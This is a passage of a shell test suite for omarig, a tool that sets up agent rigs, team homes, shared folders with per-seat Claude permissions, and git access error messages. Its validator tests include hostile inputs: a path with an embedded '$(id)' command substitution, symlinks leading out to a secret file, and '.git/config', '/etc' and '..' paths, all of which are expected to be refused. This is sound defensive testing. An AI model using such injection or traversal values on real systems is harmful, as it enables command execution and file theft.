m49 'data.update(repos=[{"name": "top-p"}], repo_dirs=["specs"]); data["rigs"] = [R("a-team", "rigs/old-team/rig.yaml")]'
h rigs-up
expect "top-level repo_dirs without any team home: refused" 'rigs.yaml: `repo_dirs:` needs a team_home'
m49 'data["rigs"] = [R("a-team", "rigs/old-team/rig.yaml", repo_dirs=["specs"])]'
h rigs-up
expect "a rig's repo_dirs without a home: refused, the rig named" 'rigs.yaml: rig a-team: `repo_dirs:` needs a team_home'
m49 "$OLD, $NEW, R(\"seat-team\")]"
h rigs-up
expect "@seat in a rig without a home: refused, the fix under the rig" 'rig seat-team: a member has cwd: "@seat" .*but the rig has no team_home .*Add team_home under the rig'
m49 'data["rigs"] = [R("a-team", team_home="~/teams/b"), R("b-team", team_home="~/teams")]'
h rigs-up
expect "nested homes, the inner one first: exit 0" '^exit=0$'
expect "nested homes, the inner one first: both laid out" '^ok$' <([ -d "$WORK/home/teams/seats/b-team/dev-impl" ] && [ -d "$WORK/home/teams/b/seats/a-team/dev-impl" ] && echo ok)
m49 'data["rigs"] = [R("a-team", team_home=None)]'
h rigs-up
expect "a rig's empty team_home: refused, the rig named" 'rigs.yaml: rig a-team: `team_home:` has no path'
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", repos=[{"name": "x"}, {"name": "x"}])]'
h rigs-up
expect "a rig's repos: a name twice refused" 'rigs.yaml: rig a-team: duplicate repo name: x'
echo "  rig_agents_md_additional per rig (AC 5): added to the shared rules"
STA="$ST/a-team/rigs/example-team"
# startup_of <staged spec>: its rig startup files' paths, one line
startup_of() { python3 -c 'import sys, yaml; print([f["path"] for f in (yaml.safe_load(open(sys.argv[1])).get("startup") or {}).get("files") or []])' "$1"; }
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", rig_agents_md_additional="team-home/a-team.md"), R("b-team", team_home="~/team-b")]'
printf '# Rules of a-team\n' >"$WORK/home/rigs/team-home/a-team.md"
h rigs-up
expect "own rig_agents_md_additional: the shared rules first" '^ok$' <(cmp -s "$STA/omarig-team-rules.md" "$RULES_SRC" && echo ok)
expect "own rig_agents_md_additional: then the rig's own file" '^ok$' <(cmp -s "$STA/omarig-rig-rules.md" "$WORK/home/rigs/team-home/a-team.md" && echo ok)
expect "own rig_agents_md_additional: both rig startup files, in that order" "^\\['omarig-team-rules.md', 'omarig-rig-rules.md'\\]$" <(startup_of "$STA/rig.yaml")
expect "no own rig_agents_md_additional: team-home/AGENTS.md only" '^ok$' <(cmp -s "$ST/b-team/rigs/example-team/omarig-team-rules.md" "$RULES_SRC" && [ ! -e "$ST/b-team/rigs/example-team/omarig-rig-rules.md" ] && echo ok)
expect "no own rig_agents_md_additional: one startup file, as before" "^\\['omarig-team-rules.md'\\]$" <(startup_of "$ST/b-team/rigs/example-team/rig.yaml")
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", rig_agents_md_additional="team-home/a-team.md")]'
printf '# Rules of a-team\n' >"$WORK/home/rigs/team-home/a-team.md"
rm "$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "no team-home/AGENTS.md: only the rig's own file" "^\\['omarig-rig-rules.md'\\]$" <(startup_of "$STA/rig.yaml")
expect "no team-home/AGENTS.md: no stale shared copy" '^ok$' <([ ! -e "$STA/omarig-team-rules.md" ] && echo ok)
expect_not "every rig with its own rig_agents_md_additional: no note about team-home/AGENTS.md" 'has no team-home/AGENTS\.md'
# a-team exists now: a second run refreshes both staged files.
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"a-team\",\"status\":\"running\"}]'
exit 0"
printf '# Rules of a-team, changed\n' >"$WORK/home/rigs/team-home/a-team.md"
cp "$RULES_SRC" "$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "a running rig's own rig_agents_md_additional: refreshed from its own file" '^ok$' <(cmp -s "$STA/omarig-rig-rules.md" "$WORK/home/rigs/team-home/a-team.md" && echo ok)
expect "a running rig launched without the shared rules: named, with the way to get them" 'a-team was launched without the team rules \(team-home/AGENTS\.md\)'
python3 -c 'import sys, yaml; d = yaml.safe_load(open(sys.argv[1])); [r.pop("rig_agents_md_additional", None) for r in d["rigs"]]; yaml.safe_dump(d, open(sys.argv[1], "w"), sort_keys=False)' "$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "the key removed from a running rig: launched without the shared rules, still named" 'a-team was launched without the team rules \(team-home/AGENTS\.md\)'
expect_not "the key removed: its own file not touched as if it were the shared one" 'Traceback'
# A rig launched with both files: a later run refreshes both.
cp "$WORK/rig.keep49" "$WORK/bin/rig"
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", rig_agents_md_additional="team-home/a-team.md")]'
printf '# Rules of a-team\n' >"$WORK/home/rigs/team-home/a-team.md"
h rigs-up
expect "launched with both files: both startup files" "^\\['omarig-team-rules.md', 'omarig-rig-rules.md'\\]$" <(startup_of "$STA/rig.yaml")
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"a-team\",\"status\":\"running\"}]'
exit 0"
printf '# Rules of a-team, changed again\n' >"$WORK/home/rigs/team-home/a-team.md"
printf '\n# One more shared rule\n' >>"$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "running with both files: the shared copy refreshed" '^ok$' <(cmp -s "$STA/omarig-team-rules.md" "$WORK/home/rigs/team-home/AGENTS.md" && echo ok)
expect "running with both files: its own copy refreshed" '^ok$' <(cmp -s "$STA/omarig-rig-rules.md" "$WORK/home/rigs/team-home/a-team.md" && echo ok)
expect "running with both files: one note for the update" '^1$' <(grep -c 'the team rules are updated in the staged copy' "$OUT")
cp "$RULES_SRC" "$WORK/home/rigs/team-home/AGENTS.md"
cp "$WORK/rig.keep49" "$WORK/bin/rig"
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", rig_agents_md_additional="team-home/a-team.md")]'
printf '# Rules of a-team\n' >"$WORK/home/rigs/team-home/a-team.md"
mkdir "$WORK/home/rigs/rigs/example-team/omarig-rig-rules.md"
h rigs-up
expect "a folder at the rig rules' name: refused with the fix" 'the team repo has a folder named omarig-rig-rules\.md beside its rig spec; .*Rename it'
expect_not "a folder at the rig rules' name: nothing started" '^rig up' "$CALLS"
# The team repo's spec already lists the staged names (a stale copy): each stays once, in order.
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", rig_agents_md_additional="team-home/a-team.md")]'
printf '# Rules of a-team\n' >"$WORK/home/rigs/team-home/a-team.md"
python3 -c 'import sys, yaml; d = yaml.safe_load(open(sys.argv[1])); d["startup"] = {"files": [{"path": "omarig-rig-rules.md"}, {"path": "omarig-team-rules.md"}]}; yaml.safe_dump(d, open(sys.argv[1], "w"), sort_keys=False)' "$WORK/home/rigs/rigs/example-team/rig.yaml"
h rigs-up
expect "stale entries of both names in the team's spec: each once, shared first" "^\\['omarig-team-rules.md', 'omarig-rig-rules.md'\\]$" <(startup_of "$STA/rig.yaml")
# rig_agents_md_additional naming the shared file itself: the seats get it once.
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", rig_agents_md_additional="team-home/AGENTS.md")]'
h rigs-up
expect "rig_agents_md_additional is team-home/AGENTS.md: delivered once" "^\\['omarig-team-rules.md'\\]$" <(startup_of "$STA/rig.yaml")
expect "rig_agents_md_additional is team-home/AGENTS.md: no second copy" '^ok$' <([ ! -e "$STA/omarig-rig-rules.md" ] && echo ok)
# A team_home without rigs and without team-home/AGENTS.md: the note still comes.
m49 'data["team_home"] = "~/team-a"; data["rigs"] = []'
rm "$WORK/home/rigs/team-home/AGENTS.md"
h rigs-up
expect "team_home, no rigs, no team-home/AGENTS.md: the note" 'team_home is set, but the team repo has no team-home/AGENTS\.md'
# rules49 <name> <python> <pattern>: a-team's rig_agents_md_additional refused before anything is made;
# team-home/link.md leads out of the repo, team-home/dot-link.md into its .hidden/.
rules49() {
  m49 "data[\"rigs\"] = [R(\"a-team\", $2)]"
  [ -e "$WORK/outside/secret.md" ] || { mkdir -p "$WORK/outside"; printf 'secret\n' >"$WORK/outside/secret.md"; }
  ln -sfn "$WORK/outside/secret.md" "$WORK/home/rigs/team-home/link.md"
  mkdir -p "$WORK/home/rigs/.hidden" && printf 'hidden\n' >"$WORK/home/rigs/.hidden/x.md"
  ln -sfn ../.hidden/x.md "$WORK/home/rigs/team-home/dot-link.md"
  h rigs-up
  expect "$1" "$3"
  expect "$1: nothing made" '^ok$' <([ ! -e "$WORK/home/team-a" ] && echo ok)
  expect_not "$1: nothing started" '^rig up' "$CALLS"
}
rules49 "rig_agents_md_additional missing: refused" 'team_home="~/team-a", rig_agents_md_additional="team-home/none.md"' 'rigs.yaml: rig a-team: rig_agents_md_additional not found: team-home/none.md'
rules49 "rig_agents_md_additional through a symlink out of the repo: refused" 'team_home="~/team-a", rig_agents_md_additional="team-home/link.md"' 'rigs.yaml: rig a-team: rig_agents_md_additional leads out of the team repo'
rules49 "rig_agents_md_additional with ..: refused" 'team_home="~/team-a", rig_agents_md_additional="../x.md"' 'rigs.yaml: rig a-team: `rig_agents_md_additional` must be a relative path inside the repo'
rules49 "rig_agents_md_additional under .git: refused" 'team_home="~/team-a", rig_agents_md_additional=".git/config"' 'rigs.yaml: rig a-team: no part of `rig_agents_md_additional` may start with `\.`'
rules49 "rig_agents_md_additional with a dot part: refused" 'team_home="~/team-a", rig_agents_md_additional="team-home/.a.md"' 'rigs.yaml: rig a-team: no part of `rig_agents_md_additional` may start with `\.`'
rules49 "rig_agents_md_additional through a symlink into a dot directory: refused" 'team_home="~/team-a", rig_agents_md_additional="team-home/dot-link.md"' 'rigs.yaml: rig a-team: rig_agents_md_additional leads into a dot directory of the team repo'
rules49 "rig_agents_md_additional without a team home: refused" 'rig_agents_md_additional="team-home/AGENTS.md"' 'rigs.yaml: rig a-team: `rig_agents_md_additional:` needs a team_home'
echo "  refused before anything is made"
# refused49 <name> <pattern>: the last run stopped with the message; no folder, no clone, no start.
refused49() {
  expect "$1" "$2"
  expect_not "$1: no traceback" 'Traceback'
  expect "$1: nothing made" '^ok$' <([ ! -e "$WORK/home/work" ] && [ ! -e "$WORK/home/team-a" ] && echo ok)
  expect_not "$1: nothing started" '^rig up' "$CALLS"
}
m49 'data["rigs"] = [R("a-team", "rigs/old-team/rig.yaml", repos=[{"name": "p", "url": "https://example.invalid/a.git"}]), R("b-team", "rigs/old-team/rig.yaml", repos=[{"name": "p", "url": "https://example.invalid/b.git"}])]'
h rigs-up
refused49 "one clone folder, two urls" 'rigs.yaml: repo p \(rig a-team\) and repo p \(rig b-team\) are both cloned to ~/work/p but with a different url or ref'
m49 'data["rigs"] = [R("a-team", "rigs/old-team/rig.yaml", repos=[{"name": "p", "ref": "main"}]), R("b-team", "rigs/old-team/rig.yaml", repos=[{"name": "p", "ref": "dev"}])]'
h rigs-up
refused49 "one clone folder, two refs" 'rigs.yaml: repo p \(rig a-team\) and repo p \(rig b-team\) are both cloned to ~/work/p but with a different url or ref'
mkdir -p "$WORK/outside/tb"
m49 'data["rigs"] = [R("a-team", team_home="~/team-a"), R("b-team", team_home="~/team-b")]'
mkdir -p "$WORK/home/team-b" && ln -sfn "$WORK/outside/tb" "$WORK/home/team-b/seats"
h rigs-up
refused49 "a symlinked seats/ in the second home: stopped before the first rig's folders" 'team_home: ~/team-b/seats is not a plain directory'
rm -rf "$WORK/home/team-b"
m49 'data["rigs"] = [R("a-team", team_home="~/team-a"), R("b-team", team_home="~/team-a/projects/x")]'
h rigs-up
refused49 "a team home inside another's projects/" 'the team_home of rig b-team lies inside projects/ of the team_home of rig a-team'
m49 'data["rigs"] = [R("a-team", team_home="~/team-a"), R("b-team", team_home="~/team-a/seats")]'
h rigs-up
refused49 "a team home that is another's seats/" 'the team_home of rig b-team lies inside seats/ of the team_home of rig a-team'
m49 'data["rigs"] = [R("a-team", team_home="~/work"), R("b-team", team_home="~/work/team-b")]'
h rigs-up
expect "work and work/team-b as homes: allowed" '^exit=0$'
# clone49 <name> <python> <clone> <pattern>: a rig without a home whose clone ~/work/<clone> exists already
# (with one file), next to a rig with a home; refused, nothing made in the clone, nothing started.
clone49() {
  m49 "data[\"rigs\"] = [R(\"old-team\", \"rigs/old-team/rig.yaml\", repos=[{\"name\": \"$3\"}]), $2]"
  mkdir -p "$WORK/home/work/$3" && printf 'x\n' >"$WORK/home/work/$3/keep"
  h rigs-up
  expect "$1" "$4"
  expect_not "$1: no traceback" 'Traceback'
  expect "$1: the clone as it was" '^keep $' <(find "$WORK/home/work/$3" -mindepth 1 | sed 's|.*/||' | tr '\n' ' ')
  expect "$1: no other folder made" '^ok$' <({ [ ! -e "$WORK/home/work/seats" ] || [ "$3" = seats ]; } && { [ ! -e "$WORK/home/work/projects" ] || [ "$3" = projects ]; } && echo ok)
  expect_not "$1: nothing started" '^rig up' "$CALLS"
}
clone49 "a team home at the clone of a rig without one: refused" 'R("new-team", team_home="~/work/foo")' foo \
  'rigs.yaml: the team_home of rig new-team \(~/work/foo\) is, or lies inside, the clone of repo foo \(rig old-team\) at ~/work/foo'
clone49 "a team home inside the clone of a rig without one: refused" 'R("new-team", team_home="~/work/foo/sub")' foo \
  'the team_home of rig new-team \(~/work/foo/sub\) is, or lies inside, the clone of repo foo \(rig old-team\)'
clone49 "a clone that is a home's projects/: refused" 'R("new-team", team_home="~/work")' projects \
  'rigs.yaml: repo projects \(rig old-team\) is cloned to ~/work/projects, inside projects/ of the team_home of rig new-team \(~/work\)'
clone49 "a clone that is a home's seats/: refused" 'R("new-team", team_home="~/work")' seats \
  'rigs.yaml: repo seats \(rig old-team\) is cloned to ~/work/seats, inside seats/ of the team_home of rig new-team \(~/work\)'
m49 'data["rigs"] = [R("old-team", "rigs/old-team/rig.yaml", repos=[{"name": "foo"}]), R("new-team", team_home="~/work")]'
h rigs-up
expect "a clone in ~/work beside a home ~/work, outside its projects/ and seats/: allowed" '^exit=0$'
rm -rf "$WORK/home/work" "$WORK/home/team-a" "$WORK/home/team-b" "$WORK/home/team-c" "$WORK/home/team-new"
cp "$WORK/rig.keep49" "$WORK/bin/rig"
echo "rig_shared_dirs: folders for the seats of one rig (OMARIG-109, A26)"
cp "$WORK/bin/rig" "$WORK/rig.keep109"
RA='R("a-team", team_home="~/team-a", repo_dirs=["specs"], repos=[{"name": "pa"}]'
RB='R("b-team", team_home="~/team-b", repo_dirs=["specs"], repos=[{"name": "pb"}]'
SA="$ST/a-team/rigs/example-team"
SB="$ST/b-team/rigs/example-team"
SHS="$WORK/home/.local/state/omarig/shared-dirs"
# rs_refused <name> <pattern>: rigs up stopped with the message, before anything started, no traceback.
rs_refused() {
  h rigs-up
  expect "$1" "$2"
  expect_not "$1: nothing started" '^rig up' "$CALLS"
  expect_not "$1: no traceback" 'Traceback'
}
# seat_rules <spec> <seat>: the Claude allow rules of one seat of a staged spec, one per line.
seat_rules() {
  python3 - "$1" "$2" <<'PY'
import sys, yaml
for pod in yaml.safe_load(open(sys.argv[1]))["pods"]:
    for m in pod["members"]:
        if f"{pod['id']}-{m['id']}" == sys.argv[2]:
            print("\n".join((m.get("claude_permissions") or {}).get("allow") or []))
PY
}
echo "  only the rig that lists it (AC 1)"
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/only-a\", \"access\": \"read-write\"}]), $RB)]"
h rigs-up
expect "own rig: exit 0" '^exit=0$'
expect "own rig: a-team's spec has the folder, read-write" "Edit\(/$RH/work/only-a/\*\*\)" "$SA/rig.yaml"
expect "own rig: a-team's seat notes list it" '[~]/work/only-a \(read and write' <(cat "$SA/shared-dirs/"*)
expect "own rig: a-team's recorded list has it" '/work/only-a/' "$SHS/a-team.json"
expect "own rig: b-team's spec is staged and recorded" '^ok$' <([ -f "$SB/rig.yaml" ] && [ -f "$SHS/b-team.json" ] && echo ok)
expect_not "own rig: nothing of it in b-team's spec, notes or recorded list" 'only-a' \
  <(cat "$SB/rig.yaml" "$SB/shared-dirs/"* "$SHS/b-team.json" 2>/dev/null)
expect "own rig: the folder is made, owner only" '^700$' <(stat -c %a "$WORK/home/work/only-a" 2>&1)
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/only-a\"}]), $RB, rig_shared_dirs=[{\"path\": \"~/work/only-b\"}])]"
h rigs-up
expect "other rig: b-team gets only-b" "Read\(/$RH/work/only-b/\*\*\)" "$SB/rig.yaml"
expect_not "other rig: a-team has nothing of only-b" 'only-b' <(cat "$SA/rig.yaml" "$SA/shared-dirs/"* "$SHS/a-team.json")
expect_not "other rig: b-team has nothing of only-a" 'only-a' <(cat "$SB/rig.yaml" "$SB/shared-dirs/"* "$SHS/b-team.json")
echo "  a path relative to the rig's team home (AC 2)"
m49 "data[\"team_home\"] = \"~/work\"; data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"extra\"}])]"
h rigs-up
expect "relative: the rig's own team home" "Read\(/$RH/team-a/extra/\*\*\)" "$SA/rig.yaml"
expect_not "relative: not the top-level one" 'work/extra' "$SA/rig.yaml"
m49 'data["rigs"] = [R("a-team", "rigs/old-team/rig.yaml", rig_shared_dirs=[{"path": "extra"}])]'
rs_refused "relative, no team home: refused, names the rig and the entry" \
  'rigs\.yaml: rig_shared_dirs: rig a-team, entry 1: the path must start with ~/ or be absolute .*under the rig or at the top for rig_shared_dirs\)'
m49 'data["rigs"] = [R("a-team", "rigs/old-team/rig.yaml", rig_shared_dirs=[{"path": "~/work/x"}])]'
h rigs-up
expect "no team home, ~/work/x: works" '^exit=0$'
expect "no team home, ~/work/x: in the spec" "Read\(/$RH/work/x/\*\*\)" "$ST/a-team/rigs/old-team/rig.yaml"
echo "  one folder in vm_shared_dirs and rig_shared_dirs (AC 3)"
m49 "data[\"vm_shared_dirs\"] = [{\"path\": \"~/work/x\"}]; data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/y\"}, {\"path\": \"~/work/x\"}])]"
rs_refused "both lists: refused, names both entries and the rig" \
  'rigs\.yaml: rig a-team: rig_shared_dirs entry 2 and vm_shared_dirs entry 1 name the same directory; list it in one of them$'
m49 'data["team_home"] = "~/team-t"; data["vm_shared_dirs"] = [{"path": "~/team-t/x"}]; data["rigs"] = [R("a-team", rig_shared_dirs=[{"path": "x"}])]'
rs_refused "both lists, once absolute and once relative: still refused" \
  'rig a-team: rig_shared_dirs entry 1 and vm_shared_dirs entry 1 name the same directory'
m49 "data[\"shared_dirs\"] = [{\"path\": \"~/work/x\"}]; data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/x\"}])]"
rs_refused "both lists, the top one under its old name: names shared_dirs" \
  'rig a-team: rig_shared_dirs entry 1 and shared_dirs entry 1 name the same directory'
echo "  twice in one list; one folder in two rigs"
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/x\"}, {\"path\": \"$WORK/home/work/x\"}])]"
rs_refused "twice in one list: refused" \
  'rigs\.yaml: rig a-team: rig_shared_dirs: entries 1 and 2 name the same directory; keep one$'
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/both\"}]), $RB, rig_shared_dirs=[{\"path\": \"~/work/both\"}])]"
h rigs-up
expect "two rigs list one folder: allowed" '^exit=0$'
for r in a-team b-team; do
  expect "two rigs list one folder: $r gets it" "Read\(/$RH/work/both/\*\*\)" "$ST/$r/rigs/example-team/rig.yaml"
done
echo "  seat_access restricts a rig's folders as the others (AC 4)"
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/keep\", \"access\": \"read-write\"}, {\"path\": \"~/work/drop\"}], seat_access={\"dev.impl\": [{\"path\": \"~/work/keep\", \"access\": \"read\"}]})]"
h rigs-up
expect "restricted: exit 0" '^exit=0$'
expect "restricted: the seat keeps the one folder, lowered to read" "^Read\(/$RH/work/keep/\*\*\)" <(seat_rules "$SA/rig.yaml" dev-impl)
expect_not "restricted: not the other one, no write" "work/drop|Edit\(/$RH/work/keep" <(seat_rules "$SA/rig.yaml" dev-impl)
expect "restricted: another seat has both" "work/drop" <(seat_rules "$SA/rig.yaml" spec-req)
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/ro\"}], seat_access={\"dev.impl\": [{\"path\": \"~/work/ro\", \"access\": \"read-write\"}]})]"
rs_refused "a seat can't raise a rig folder's access" 'rig a-team, seat dev\.impl, entry 1: the team lists this directory as read; a seat can.t raise its access'
m49 "data[\"rigs\"] = [$RA, seat_access={\"dev.impl\": [{\"path\": \"~/work/only-b\"}]}), $RB, rig_shared_dirs=[{\"path\": \"~/work/only-b\"}])]"
rs_refused "a seat path in another rig's rig_shared_dirs: refused" \
  "rig a-team, seat dev\.impl, entry 1: the directory is not in the team's vm_shared_dirs or this rig's rig_shared_dirs"
echo "  a folder omarig derives"
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"projects/pa/specs\", \"access\": \"read\"}])]"
h rigs-up
expect "derived: the rig's entry wins, read" "Read\(/$RH/team-a/projects/pa/specs/\*\*\)" "$SA/rig.yaml"
expect_not "derived: no write from the derived entry" "Edit\(/$RH/team-a/projects/pa/specs/" <(seat_rules "$SA/rig.yaml" dev-impl)
expect "derived: once in the seat note" '^1$' <(grep -c 'projects/pa/specs' "$SA/shared-dirs/dev-impl.md")
echo "  docs: true"
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/d\", \"docs\": True}])]"
h rigs-up
expect "docs on a rig entry: the seat note marks it" '[~]/work/d \(read only, do not write there; the person you work for reads this folder\)' "$SA/shared-dirs/dev-impl.md"
m49 "data[\"rigs\"] = [$RA, rig_shared_dirs=[{\"path\": \"~/work/d\"}], seat_access={\"dev.impl\": [{\"path\": \"~/work/d\", \"docs\": True}]})]"
rs_refused "docs on a seat entry: refused, names both keys" \
  'rig a-team, seat dev\.impl, entry 1: `docs` belongs on the team.s vm_shared_dirs or rig_shared_dirs entry for this directory'
echo "  bad entries, as in vm_shared_dirs"
# rs_bad <name> <entries, indented for a rig> <pattern>: rig a-team (old cwds, no team home) with this
# rig_shared_dirs stops before anything starts, names the rig and the entry, and echoes no value.
rs_bad() {
  shared_rigs ""
  printf '    rig_shared_dirs:\n%s\n' "$2" >>"$WORK/home/rigs/rigs.yaml"
  rs_refused "$1" "$3"
  expect_not "$1: no value echoed" '[$][(]id[)]|my specs' "$OUT"
}
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
{
  rs_bad "rig: a relative path, no home" "      - path: work/specs" 'rig_shared_dirs: rig team-a, entry 1: the path must start with ~/'
  rs_bad "rig: a .." "      - path: ~/work/../x" 'rig_shared_dirs: rig team-a, entry 1: write the path plainly: no `\.\.`'
  rs_bad "rig: /etc" "      - path: /etc" 'rig team-a, entry 1: the directory must be strictly below your home'
  rs_bad "rig: a dot part" "      - path: ~/work/.hidden" 'rig team-a, entry 1: no part of the path may start with'
  rs_bad "rig: home itself" "      - path: $WORK/home" 'rig team-a, entry 1: the directory must be strictly below your home'
  rs_bad "rig: the team repo" "      - path: ~/rigs" 'rig team-a, entry 1: .*overlaps the team repo'
  rs_bad "rig: a space, a \$(id)" "      - path: \"~/work/my specs\$(id)\"" 'rig team-a, entry 1: the path may use only letters'
  rs_bad "rig: an unknown key" "      - path: ~/work/specs
        colour: red" 'rig_shared_dirs: rig team-a, entry 1 has an unknown key'
  rs_bad "rig: a bad access" "      - path: ~/work/specs
        access: write" 'rig team-a, entry 1: access must be `read`'
  rs_bad "rig: a string entry" "      - ~/work/specs" 'rig_shared_dirs: rig team-a, entry 1 must be a mapping'
  rs_bad "rig: docs: yes" "      - path: ~/work/specs
        docs: \"yes\"" 'rig team-a, entry 1: docs must be true or false'
}
shared_rigs ""
printf '    rig_shared_dirs: ~/work/specs\n' >>"$WORK/home/rigs/rigs.yaml"
rs_refused "rig: not a list" 'rigs\.yaml: rig team-a: `rig_shared_dirs:` must be a list'
shared_rigs ""
{ printf '    rig_shared_dirs:\n'; for i in $(seq 1 17); do printf '      - path: ~/work/d%s\n' "$i"; done; } >>"$WORK/home/rigs/rigs.yaml"
rs_refused "rig: 17 entries" 'rigs\.yaml: rig team-a: rig_shared_dirs: at most 16 entries \(got 17\)'
shared_rigs ""
{ printf '    rig_shared_dirs:\n'; for i in $(seq 1 16); do printf '      - path: ~/work/d%s\n' "$i"; done; } >>"$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "rig: 16 entries: allowed" '^exit=0$'
echo "  the key at the top level; no old name"
shared_rigs 'rig_shared_dirs:
  - path: ~/work/specs'
rs_refused "at the top level: refused" 'rigs\.yaml: `rig_shared_dirs:` belongs under a rig'
hq legacy-keys >"$HQ/lk"
expect_empty "legacy-keys: nothing for rig_shared_dirs at the top" "$HQ/lk"
shared_rigs ""
printf '    rig_shared_dirs:\n      - path: ~/work/specs\n' >>"$WORK/home/rigs/rigs.yaml"
hq legacy-keys >"$HQ/lk"
expect_empty "legacy-keys: nothing for rig_shared_dirs under a rig" "$HQ/lk"
expect "KEY_RENAMES: still three rows, none for rig_shared_dirs" '^3 False$' \
  <(HOME="$WORK/home" python3 -I -c 'import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("omarig_vm", sys.argv[1])
m = importlib.util.module_from_spec(importlib.util.spec_from_loader("omarig_vm", loader))
loader.exec_module(m)
print(len(m.KEY_RENAMES), any("rig_shared_dirs" in r[:2] for r in m.KEY_RENAMES))' "$WORK/opt/omarig-vm" 2>&1)
echo "  a running rig whose list gains a folder"
m49 "data[\"rigs\"] = [$RA)]"
h rigs-up
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"a-team\",\"status\":\"running\"}]'
exit 0"
set_manifest 'data["rigs"][0]["rig_shared_dirs"] = [{"path": "~/work/new-a", "access": "read-write"}]'
h rigs-up
expect "running, gains a folder: the note, once" '^1$' <(grep -c 'vm_shared_dirs changed for a-team: the permissions apply at its next launch' "$OUT")
expect "running, gains a folder: the seats get it" 'rig seat set-permissions dev-impl@a-team --rules .* --operator omarig' "$CALLS"
expect "running, gains a folder: the recorded list has it" '/work/new-a/' "$SHS/a-team.json"
expect "running, gains a folder: one call per seat" '^1$' <(grep -c 'rig seat set-permissions dev-impl@a-team' "$CALLS")
h rigs-up
expect_not "running, a second run: nothing called" 'seat set-permissions' "$CALLS"
expect_not "running, a second run: no note" 'vm_shared_dirs changed'
cp "$WORK/rig.keep109" "$WORK/bin/rig"
rm -rf "$WORK/home/work" "$WORK/home/team-a" "$WORK/home/team-b" "$WORK/home/team-t"
echo "git access failures (OMARIG-46, A35)"
# git fails clone and fetch with the text in $WORK/git-err (printf %b) and exit 128; anything else is the real git.
stub git "case \" \$* \" in *' clone '*|*' fetch '*) echo \"\$LC_ALL \$GIT_TERMINAL_PROMPT\" >'$WORK/git-env'
  printf '%b' \"\$(cat '$WORK/git-err')\" >&2; exit 128;; esac
exec /usr/bin/git \"\$@\""
mkdir -p "$WORK/home/.ssh"
KEY="ssh-ed25519 $(printf 'A%.0s' $(seq 68)) omarig@test"
echo "$KEY" >"$WORK/home/.ssh/id_ed25519.pub"
# gf <clone|fetch|up> <url> <git's stderr>: rigs-pull's clone or fetch, or rigs-up's clone of a rigs.yaml repo.
gf() {
  printf '%s' "$3" >"$WORK/git-err"
  rm -rf "$WORK/home/rigs" "$WORK/home/work/proj"
  case $1 in
    clone) printf 'RIGS_REPO_URL=%s\n' "$2" >"$WORK/opt/vm.env"; h rigs-pull ;;
    fetch) printf 'RIGS_REPO_URL=%s\n' "$2" >"$WORK/opt/vm.env"
      /usr/bin/git init -q -b main "$WORK/home/rigs"
      /usr/bin/git -C "$WORK/home/rigs" remote add origin "$2"
      h rigs-pull ;;
    up) rm -f "$WORK/opt/vm.env"; team "$(printf 'repos:\n  - name: proj\n    url: "%s"' "$2")"; h rigs-up ;;
  esac
}
# first: the line right after git's clone or fetch echo.
first() { grep -A1 -E '^   \$ git .*(clone|fetch) ' "$OUT" | sed -n 2p; }
SSH_ERR='git@gl.example.com: Permission denied (publickey).\nfatal: Could not read from remote repository.\n'
HTTPS_ERR="fatal: Authentication failed for 'https://gl.example.com/org/repo.git/'\n"
for call in clone fetch up; do
  what='team rigs repo'; [ "$call" = up ] && what='repo proj \(rigs\.yaml\)'
  for url in git@gl.example.com:org/repo.git ssh://git@gl.example.com:2222/org/repo.git https://gl.example.com/org/repo.git; do
    case $url in https*) err=$HTTPS_ERR; line='No git access for gl\.example\.com: omarig git-token gl\.example\.com\.$' ;;
      *) err=$SSH_ERR; line="The VM's SSH key isn't on the agents' account at gl\\.example\\.com\\. Add it, or use the HTTPS URL with omarig git-token gl\\.example\\.com\\.\$" ;;
    esac
    gf "$call" "$url" "$err"
    expect "$call $url: the cause and the fix first" "^omarig-vm: $what: $line" <(first)
    expect "$call $url: git's text after it" '^1$' <(awk '/^git said:$/{f=1} /Permission denied|Authentication failed/{print f+0; exit}' "$OUT")
    expect "$call $url: exit 1" '^exit=1$'
  done
done
gf clone git@gl.example.com:org/repo.git "$SSH_ERR"
expect "key: the VM's key once, on its own line" '^1$' <(grep -c "^$KEY\$" "$OUT")
expect_not "key on another host: no git-setup line (OMARIG-78)" 'git-setup'
expect "key: no ~ path to type" '^0$' <(grep -c '~' "$OUT")
gf clone git@gl.example.com:org/repo.git 'ERROR: Repository not found.\nfatal: Could not read from remote repository.\n'
expect "key: by repository not found" "SSH key isn't on the agents' account at gl\\.example\\.com"
